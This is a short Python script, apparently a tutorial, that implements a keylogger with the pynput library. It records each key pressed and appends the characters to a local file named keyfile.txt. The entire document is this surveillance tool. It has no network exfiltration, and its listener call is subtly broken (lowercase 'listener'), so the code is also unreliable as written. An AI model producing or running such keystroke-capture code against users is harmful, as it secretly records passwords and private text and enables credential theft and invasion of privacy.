#We'll use the keyboard module in pynput for tracking the users keyboard activities 
from pynput import keyboard 

#3. defining our function that will later trigger our clause
def keyPressed(key):
        
        #just prints the pressed key to ourselves
        print(str(key)) 

        #Actually writes and saves the pressed key into a specified file
        with open("keyfile.txt", 'a') as logKey :
            try:
                char = key.char
                logKey.write(char)
            except:
                 print("Error getting char")

#1. Clause: "If the Program is launched"
if __name__ == "__main__":

    #2. Create a Listener Object
    listener = keyboard.listener(on_press = keyPressed)
    listener.start()
    input()